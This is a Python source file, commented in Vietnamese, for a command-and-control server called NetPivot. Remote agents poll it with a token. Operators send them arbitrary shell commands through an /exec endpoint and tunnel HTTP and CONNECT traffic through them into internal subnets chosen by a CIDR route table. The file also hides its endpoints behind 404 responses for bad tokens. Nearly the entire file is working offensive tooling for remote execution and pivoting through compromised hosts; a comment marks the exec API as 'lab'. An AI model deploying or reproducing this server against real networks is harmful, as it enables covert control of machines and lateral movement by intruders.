#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""NetPivot C2 server + egress proxy (chỉ thư viện chuẩn Python).

Một tiến trình, nhiều listener:

1. Kênh C2 cho từng agent — BẢNG ĐỊNH TUYẾN PIVOT:
     PIVOT_AGENTS="pivot1:8080:8443,pivot2:8082:8442"
   mỗi mục là  tên:cổng_HTTP[:cổng_HTTPS].  Mỗi agent có một AgentState riêng
   (tunnel, task, kết quả, bộ đếm). Các endpoint:
     POST /agent/poll  (X-Agent-Token)  {"sid","rx":[frame],"results":[task]}
         -> {"tasks":[...],"tx":[frame],"more":bool}      (long-poll tối đa PIVOT_HOLD giây)
     POST /exec        {"cmd","timeout"} -> {"rc","out"}
     GET  /status      -> trạng thái agent của listener này + bảng route
   Token sai -> HTTP 404 (không lộ endpoint).

2. HTTP proxy :8081 (PIVOT_PROXY_PORT)
     - request absolute-URI  GET http://host/path -> tunnel tới host:80
     - CONNECT host:443 / host:port             -> tunnel TCP trong suốt, TLS đầu-cuối
   Đích của mỗi kết nối được chọn theo bảng route CIDR -> agent (longest-prefix
   match, giống bảng định tuyến): PIVOT_ROUTES="172.28.30.0/24=pivot2,default=pivot1".

Mỗi kết nối proxy là một tunnel (cid). Server KHÔNG mở kết nối TCP nào vào agent;
mọi thứ đi trên các HTTP response của /agent/poll.

Frame server->agent : {"cid","cmd":"open","host","port"} {"cid","d":b64} {"cid","e":1} {"cid","cmd":"close"}
Frame agent->server : {"cid","d":b64} {"cid","e":1} {"cid","err":"..."}
Half-close: mỗi chiều có cờ e=1 riêng; tunnel chỉ đóng khi cả hai chiều xong.
"""
from __future__ import annotations

import base64
import hmac
import ipaddress
import json
import os
import queue
import socket
import ssl
import sys
import threading
import time
import urllib.parse
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (os.path.dirname(_HERE), _HERE):
    if _p not in sys.path:
        sys.path.insert(0, _p)
try:
    from tunnel.common import CHUNK, TOKEN  # noqa: E402
except ImportError:  # khi chỉ thư mục tunnel/ được mount
    from common import CHUNK, TOKEN  # noqa: F401

PROXY_PORT = int(os.environ.get("PIVOT_PROXY_PORT", "8081"))
MAX_FRAMES = int(os.environ.get("PIVOT_MAX_FRAMES", "48"))              # frame tối đa mỗi response poll
MAX_BYTES = int(os.environ.get("PIVOT_MAX_BYTES", str(1024 * 1024)))   # payload tối đa mỗi poll
HOLD = float(os.environ.get("PIVOT_HOLD", "1.0"))                      # long-poll giữ tối đa khi agent rảnh hoàn toàn (giây)
# Khi agent đang có tunnel mở, chờ tối đa ACTIVE_HOLD giây thôi: dữ liệu trả về từ
# target có thể xuất hiện ở bất kỳ thời điểm nào, giữ poll lâu sẽ cộng ngay độ trễ đó
# vào RTT của request (đo được ~1s với HOLD=1.0). Có tunnel -> poll ngắn để hạ độ trễ.
ACTIVE_HOLD = float(os.environ.get("PIVOT_ACTIVE_HOLD", "0.02"))
OPEN_TIMEOUT = float(os.environ.get("PIVOT_OPEN_TIMEOUT", "20"))


class Tunnel:
    def __init__(self, state: "AgentState", host: str, port: int):
        self.cid = uuid.uuid4().hex[:12]
        self.state = state
        self.host = host
        self.port = port
        self.up: queue.Queue = queue.Queue()      # proxy client -> agent (None = proxy đóng chiều ghi)
        self.down: queue.Queue = queue.Queue()    # agent -> proxy client (None = target đóng / hết dữ liệu)
        self.opened = threading.Event()           # frame open đã nằm trong response poll
        self.open_sent = False
        self.eof_up_sent = False
        self.eof_down_seen = False
        self.close_sent = False
        self.reap = False
        self.error = ""
        self.bytes_up = 0
        self.bytes_down = 0


class AgentState:
    def __init__(self, name: str):
        self.name = name
        self.lock = threading.Lock()
        self.cond = threading.Condition(self.lock)
        self.tunnels: dict[str, Tunnel] = {}
        self.tasks: list[dict] = []
        self.results: dict[str, list] = {}
        self.sid = ""
        self.last_poll = 0.0
        self.polls = 0
        self.stats = {
            "connect": 0, "http": 0, "errors": 0,
            "up_bytes": 0, "down_bytes": 0, "frames_tx": 0, "frames_rx": 0, "idle_polls": 0,
        }

    def wake(self) -> None:
        """Đánh thức poll đang bị long-poll giữ lại."""
        with self.cond:
            self.cond.notify_all()

    def online(self) -> bool:
        return bool(self.last_poll) and (time.time() - self.last_poll) < max(2.0, HOLD + 1.5)

    # ---------- API điều khiển (lab) ----------
    def submit_exec(self, cmd: str, timeout: float = 20.0) -> dict:
        tid = uuid.uuid4().hex[:8]
        slot = [threading.Event(), {}]
        with self.cond:
            self.results[tid] = slot
            self.tasks.append({"id": tid, "cmd": cmd})
            self.cond.notify_all()
        if not slot[0].wait(timeout):
            with self.lock:
                self.results.pop(tid, None)
                self.tasks = [t for t in self.tasks if t["id"] != tid]
            return {"rc": 124, "out": f"không có agent trả lời trong {timeout:.0f}s"}
        with self.lock:
            del self.results[tid]
        return slot[1]

    def status(self) -> dict:
        age = time.time() - self.last_poll if self.last_poll else None
        return {
            "agent": self.name,
            "sid": self.sid,
            "online": self.online(),
            "last_poll_age": round(age, 3) if age is not None else None,
            "polls": self.polls,
            "active_tunnels": len(self.tunnels),
            "tasks_pending": len(self.tasks),
            "results_pending": len(self.results),
            "stats": dict(self.stats),
        }


REGISTRY: dict[str, AgentState] = {}
ROUTES: list[tuple[ipaddress._BaseNetwork, str]] = []
DEFAULT_AGENT: str | None = None


def register_agents(spec: str) -> list[tuple[str, int, int | None]]:
    """Đọc spec 'pivot1:8080:8443,pivot2:8082:8442' -> danh sách listener."""
    listeners: list[tuple[str, int, int | None]] = []
    for item in spec.split(","):
        item = item.strip()
        if not item:
            continue
        parts = item.split(":")
        name, http_port = parts[0].strip(), int(parts[1])
        https_port = int(parts[2]) if len(parts) > 2 and parts[2].strip() else None
        REGISTRY.setdefault(name, AgentState(name))
        listeners.append((name, http_port, https_port))
    return listeners


def load_routes(spec: str) -> None:
    global DEFAULT_AGENT
    routes: list[tuple[ipaddress._BaseNetwork, str]] = []
    for item in spec.split(","):
        if "=" not in item:
            continue
        cidr, _, name = item.partition("=")
        cidr, name = cidr.strip(), name.strip()
        if cidr.lower() == "default":
            DEFAULT_AGENT = name
            continue
        try:
            routes.append((ipaddress.ip_network(cidr, strict=False), name))
        except ValueError:
            continue
    routes.sort(key=lambda pair: pair[0].prefixlen, reverse=True)   # longest-prefix match trước
    ROUTES[:] = routes


def _resolve_ip(host: str) -> str:
    host = host.strip("[]")
    try:
        ipaddress.ip_address(host)
        return host
    except ValueError:
        pass
    try:
        infos = socket.getaddrinfo(host, None, type=socket.SOCK_STREAM)
        return infos[0][4][0] if infos else host
    except OSError:
        return host


def select_agent(host: str) -> AgentState | None:
    """Chọn pivot theo đích: CIDR dài nhất khớp trước, không khớp thì default."""
    try:
        ip = ipaddress.ip_address(_resolve_ip(host))
        if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped:
            ip = ip.ipv4_mapped
    except ValueError:
        ip = None
    if ip is not None:
        for net, name in ROUTES:
            if ip.version == net.version and ip in net and name in REGISTRY:
                return REGISTRY[name]
    if DEFAULT_AGENT and DEFAULT_AGENT in REGISTRY:
        return REGISTRY[DEFAULT_AGENT]
    return None


def _build_tx(state: AgentState) -> tuple[list[dict], bool]:
    """Ghép frame server->agent; gọi khi đang giữ state.lock."""
    tx: list[dict] = []
    frames_left, bytes_left = MAX_FRAMES, MAX_BYTES
    more = False
    for cid, tun in state.tunnels.items():
        if frames_left <= 0 or bytes_left <= 0:
            more = True
            break
        if not tun.open_sent:
            tun.open_sent = True
            tun.opened.set()          # frame open nằm trong response này -> proxy gửi byte được ngay
            tx.append({"cid": cid, "cmd": "open", "host": tun.host, "port": tun.port})
            frames_left -= 1
        if tun.eof_up_sent and tun.eof_down_seen and not tun.close_sent and tun.down.empty():
            tun.close_sent = True
            tx.append({"cid": cid, "cmd": "close", "reason": "eof"})
            frames_left -= 1
            tun.reap = True
            continue
        while frames_left > 0 and bytes_left > 0:
            try:
                item = tun.up.get_nowait()
            except queue.Empty:
                break
            if item is None:           # proxy client đóng chiều ghi
                if not tun.eof_up_sent:
                    tun.eof_up_sent = True
                    tx.append({"cid": cid, "e": 1})
                    frames_left -= 1
                continue
            tx.append({"cid": cid, "d": base64.b64encode(item).decode("ascii")})
            tun.bytes_up += len(item)
            frames_left -= 1
            bytes_left -= len(item)
        if not tun.up.empty():
            more = True
    for cid, tun in list(state.tunnels.items()):
        if tun.reap and tun.eof_down_seen and tun.down.empty():
            state.tunnels.pop(cid, None)
            state.stats["up_bytes"] += tun.bytes_up
            state.stats["down_bytes"] += tun.bytes_down
    return tx, more


def poll_agent(state: AgentState, body: dict) -> dict:
    """Một vòng poll của agent: nhận frame vào, ghép frame ra (long-poll), gom task."""
    sid = str(body.get("sid", "agent"))
    poll_start = time.monotonic()
    with state.cond:
        state.sid = sid
        state.last_poll = time.time()
        state.polls += 1

        # 1) Kết quả task
        for res in body.get("results", []):
            slot = state.results.get(res.get("id", ""))
            if slot:
                slot[1].update({"rc": res.get("rc", 0), "out": res.get("out", "")})
                slot[0].set()

        # 2) Frame dữ liệu agent -> proxy client
        rx = body.get("rx", [])
        rx_had = bool(rx)                  # agent vừa gửi dữ liệu lên -> trả response ngay để proxy nhận
        if rx:
            state.stats["frames_rx"] += len(rx)
        for fr in rx:
            tun = state.tunnels.get(fr.get("cid", ""))
            if tun is None:
                continue
            if fr.get("d"):
                data = base64.b64decode(fr["d"])
                tun.bytes_down += len(data)
                tun.down.put(data)
            if fr.get("err"):
                tun.error = fr["err"]
            if fr.get("e"):
                tun.eof_down_seen = True
                tun.down.put(None)

        # 3) Long-poll: chờ tới khi có frame/task hoặc hết hạn (hạn phụ thuộc có tunnel hay không)
        while True:
            tx, more = _build_tx(state)
            tasks, state.tasks = state.tasks, []
            if tx or tasks or more or rx_had:
                break

            limit = ACTIVE_HOLD if state.tunnels else HOLD
            remaining = limit - (time.monotonic() - poll_start)
            if remaining <= 0:
                break
            state.cond.wait(timeout=remaining)
        state.stats["frames_tx"] += len(tx)
        if not (tx or tasks or more or rx_had):
            state.stats["idle_polls"] += 1
    return {"tasks": tasks, "tx": tx, "more": more}


def token_ok(headers) -> bool:
    if not TOKEN:                      # thiếu PIVOT_TOKEN -> từ chối tất cả
        return False
    return hmac.compare_digest(headers.get("X-Agent-Token", ""), TOKEN)


class C2Handler(BaseHTTPRequestHandler):
    """Handler C2; lớp con do make_c2_handler() sinh ra, có thuộc tính state."""

    protocol_version = "HTTP/1.1"
    server_version = "netpivot-c2"
    disable_nagle_algorithm = True      # ghi header + body không bị delayed-ACK 40ms
    state: AgentState

    def log_message(self, fmt, *args):
        pass

    def _send(self, code: int, obj):
        raw = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()
        try:
            self.send_response(code)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
        except OSError:
            pass  # agent đã đóng kết nối long-poll

    def _json(self) -> dict:
        try:
            n = int(self.headers.get("Content-Length", "0") or 0)
            data = json.loads(self.rfile.read(n) or b"{}")
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}

    def do_POST(self):
        path = urllib.parse.urlsplit(self.path).path
        if not token_ok(self.headers):
            return self._send(404, {"err": "not found"})
        if path == "/agent/poll":
            return self._send(200, poll_agent(self.state, self._json()))
        if path == "/exec":
            body = self._json()
            timeout = float(body.get("timeout", 20))
            return self._send(200, self.state.submit_exec(str(body.get("cmd", "")), timeout))
        self._send(404, {"err": "not found"})

    def do_GET(self):
        if urllib.parse.urlsplit(self.path).path != "/status" or not token_ok(self.headers):
            return self._send(404, {"err": "not found"})
        with self.state.lock:
            payload = self.state.status()
        payload["agents"] = [
            {"agent": st.name, "online": st.online()} for st in REGISTRY.values()
        ]
        payload["routes"] = [{"cidr": str(net), "agent": name} for net, name in ROUTES]
        payload["default_agent"] = DEFAULT_AGENT
        payload["hold"] = HOLD
        payload["active_hold"] = ACTIVE_HOLD
        return self._send(200, payload)


def make_c2_handler(state: AgentState):
    return type(f"C2Handler_{state.name}", (C2Handler,), {"state": state})


class ProxyHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "netpivot-proxy"
    disable_nagle_algorithm = True

    def log_message(self, fmt, *args):
        pass

    def _open(self, host: str, port: int) -> Tunnel | None:
        state = select_agent(host)
        if state is None:
            self.send_error(502, f"không có pivot nào cho đích {host}")
            return None
        tun = Tunnel(state, host, port)
        with state.cond:
            state.tunnels[tun.cid] = tun
            state.cond.notify_all()      # poll đang bị giữ sẽ trả ngay frame open
        if not tun.opened.wait(OPEN_TIMEOUT):
            tun.error = "timeout chờ agent poll (agent offline?)"
            with state.cond:
                state.tunnels.pop(tun.cid, None)
            with state.lock:
                state.stats["errors"] += 1
            self.send_error(504, f"pivot '{state.name}' không mở được tunnel: {tun.error}")
            return None
        return tun

    def do_CONNECT(self):
        host, _, port_s = self.path.rpartition(":")
        host = host.strip("[]")
        try:
            port = int(port_s or 443)
        except ValueError:
            return self.send_error(400, "CONNECT cần host:port")
        st = select_agent(host)
        if st is not None:
            with st.lock:
                st.stats["connect"] += 1
        tun = self._open(host, port)
        if tun is None:
            return
        self.close_connection = True
        self.wfile.write(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        self.wfile.flush()
        self._relay(tun)

    def _do_absolute(self):
        parts = urllib.parse.urlsplit(self.path)
        if parts.scheme != "http" or not parts.hostname:
            return self.send_error(400, "cần URL http:// (https đi qua CONNECT)")
        host, port = parts.hostname, parts.port or 80
        path = (parts.path or "/") + (("?" + parts.query) if parts.query else "")
        st = select_agent(host)
        if st is not None:
            with st.lock:
                st.stats["http"] += 1
        tun = self._open(host, port)
        if tun is None:
            return
        n = int(self.headers.get("Content-Length", "0") or 0)
        body = self.rfile.read(n) if n else b""
        head = [f"{self.command} {path} HTTP/1.1", f"Host: {parts.netloc}"]
        for key in ("User-Agent", "Accept", "Accept-Language", "Content-Type", "Content-Length",
                    "Authorization", "Cookie", "Referer"):
            val = self.headers.get(key)
            if val:
                head.append(f"{key}: {val}")
        head.append("Connection: close")
        tun.up.put(("\r\n".join(head) + "\r\n\r\n").encode("latin-1") + body)
        tun.up.put(None)
        tun.state.wake()
        # Ghi response trả về nguyên byte ra client (status line + headers + body)
        while True:
            item = tun.down.get()
            if item is None:
                break
            try:
                self.wfile.write(item)
                self.wfile.flush()
            except OSError:
                break
        self.close_connection = True

    do_GET = _do_absolute
    do_POST = _do_absolute
    do_HEAD = _do_absolute

    def _relay(self, tun: Tunnel):
        sock = self.connection
        sock.settimeout(None)

        def client_to_agent():
            try:
                while True:
                    data = sock.recv(CHUNK)
                    if not data:
                        break
                    tun.up.put(data)
                    tun.state.wake()
            except OSError:
                pass
            finally:
                tun.up.put(None)
                tun.state.wake()

        def agent_to_client():
            try:
                while True:
                    item = tun.down.get()
                    if item is None:
                        break
                    sock.sendall(item)
            except OSError:
                pass
            finally:
                try:
                    sock.shutdown(socket.SHUT_WR)
                except OSError:
                    pass

        t1 = threading.Thread(target=client_to_agent, daemon=True)
        t2 = threading.Thread(target=agent_to_client, daemon=True)
        t1.start()
        t2.start()
        t1.join()
        t2.join()


class TLSServer(ThreadingHTTPServer):
    """ThreadingHTTPServer bọc từng kết nối vào TLS ngay khi accept."""

    def __init__(self, addr, handler, ssl_ctx: ssl.SSLContext | None = None):
        super().__init__(addr, handler)
        self.ssl_ctx = ssl_ctx

    def get_request(self):
        sock, peer = super().get_request()
        if self.ssl_ctx is None:
            return sock, peer
        try:
            return self.ssl_ctx.wrap_socket(sock, server_side=True), peer
        except (ssl.SSLError, OSError):
            sock.close()
            raise


def make_ssl_context() -> ssl.SSLContext | None:
    cert, key = os.environ.get("PIVOT_TLS_CERT", ""), os.environ.get("PIVOT_TLS_KEY", "")
    if not cert or not key:
        return None
    ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.load_cert_chain(cert, key)
    return ctx


class QuietServer(TLSServer):
    def handle_error(self, request, client_address):
        pass  # client đóng ngang (hoặc probe quét cổng) không cần in traceback


def serve(handler, port: int, ssl_ctx: ssl.SSLContext | None = None) -> ThreadingHTTPServer:
    srv = QuietServer(("0.0.0.0", port), handler, ssl_ctx)
    srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main():
    listeners = register_agents(os.environ.get("PIVOT_AGENTS", "pivot1:8080:8443"))
    load_routes(os.environ.get("PIVOT_ROUTES", "default=pivot1"))
    ssl_ctx = make_ssl_context()
    servers: list[ThreadingHTTPServer] = []
    for name, http_port, https_port in listeners:
        state = REGISTRY[name]
        servers.append(serve(make_c2_handler(state), http_port))
        suffix = ""
        if https_port and ssl_ctx is not None:
            servers.append(serve(make_c2_handler(state), https_port, ssl_ctx))
            suffix = f"  C2=https://0.0.0.0:{https_port}"
        print(f"[server] agent={name}  C2=http://0.0.0.0:{http_port}{suffix}", flush=True)
    proxy_tls = os.environ.get("PIVOT_PROXY_TLS", "0") == "1"
    servers.append(serve(ProxyHandler, PROXY_PORT, ssl_ctx if proxy_tls else None))
    route_text = ",".join(f"{net}->{name}" for net, name in ROUTES)
    if DEFAULT_AGENT:
        route_text += f",default->{DEFAULT_AGENT}"
    scheme = "https" if proxy_tls else "http"
    print(f"[server] proxy={scheme}://0.0.0.0:{PROXY_PORT}  hold={HOLD}s  routes={route_text}", flush=True)
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        pass
    finally:
        for srv in servers:
            srv.shutdown()


if __name__ == "__main__":
    main()
